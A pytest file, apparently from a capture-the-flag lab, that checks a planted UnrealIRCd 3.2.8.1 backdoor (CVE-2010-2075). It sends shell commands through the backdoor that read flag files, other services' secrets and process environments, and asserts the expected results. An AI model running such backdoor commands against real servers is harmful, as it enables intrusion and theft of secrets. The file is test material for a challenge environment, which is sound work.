"""Port 6667 : identification UnrealIRCd, porte dérobée 3.2.8.1 (``AB;``, CVE-2010-2075).

La porte dérobée exécute la commande détachée, sans canal de sortie (voir ``_run_backdoor`` dans
``services/irc/server.py``) : on la fait écrire son résultat dans un fichier du dossier personnel d'``irc``, puis on
le relit en root (``Target.exec_root``) — l'inspection se fait après coup, pas en contournant la porte dérobée.
"""
import time

from conftest import FLAGS
from helpers import irc_backdoor, irc_connect, irc_register, irc_version


def _run_backdoor_and_read(target, command: str, wait: float = 1.5) -> str:
    marker = f"/home/irc/test-{hash(command) & 0xffff}.txt"
    s = irc_connect(target.port(6667))
    irc_backdoor(s, f"({command}) > {marker} 2>&1")
    s.close()
    time.sleep(wait)
    code, out = target.exec_root(["cat", marker])
    assert code == 0, f"le fichier-marqueur n'a pas été créé : {out!r}"
    return out.decode(errors="replace")


def test_version_reply_announces_unrealircd(target):
    s = irc_connect(target.port(6667))
    irc_register(s)
    reply = irc_version(s)
    s.close()
    assert "Unreal3.2.8.1" in reply
    assert reply.split()[1] == "351"   # RPL_VERSION


def test_backdoor_works_without_prior_registration(target):
    """La porte dérobée agit sur la ligne brute, avant tout NICK/USER (voir le commentaire du module)."""
    out = _run_backdoor_and_read(target, "echo sans-enregistrement")
    assert out.strip() == "sans-enregistrement"


def test_backdoor_runs_as_irc_uid(target):
    out = _run_backdoor_and_read(target, "id")
    assert "uid=2001(irc) gid=2001(irc) groups=2001(irc)" in out


def test_backdoor_gives_the_unrealircd_flag(target):
    out = _run_backdoor_and_read(target, "cat /home/irc/flag.txt")
    assert out.strip() == FLAGS["ctf-metasploit-unrealircd"]


def test_backdoor_cannot_read_other_services_flags(target):
    out = _run_backdoor_and_read(target, "cat /home/ftp/flag.txt /srv/ftp/flag.txt /var/www/html/hidden/flag.txt")
    assert "Permission denied" in out
    for fid in ("ctf-metasploit-vsftpd-234", "ctf-metasploit-ftp-anonymous", "ctf-metasploit-http-hidden"):
        assert FLAGS[fid] not in out


def test_backdoor_cannot_read_flags_from_proc_environ(target):
    out = _run_backdoor_and_read(target, "cat /proc/[0-9]*/environ 2>/dev/null | tr '\\0' '\\n'")
    assert "ESNA_test_" not in out
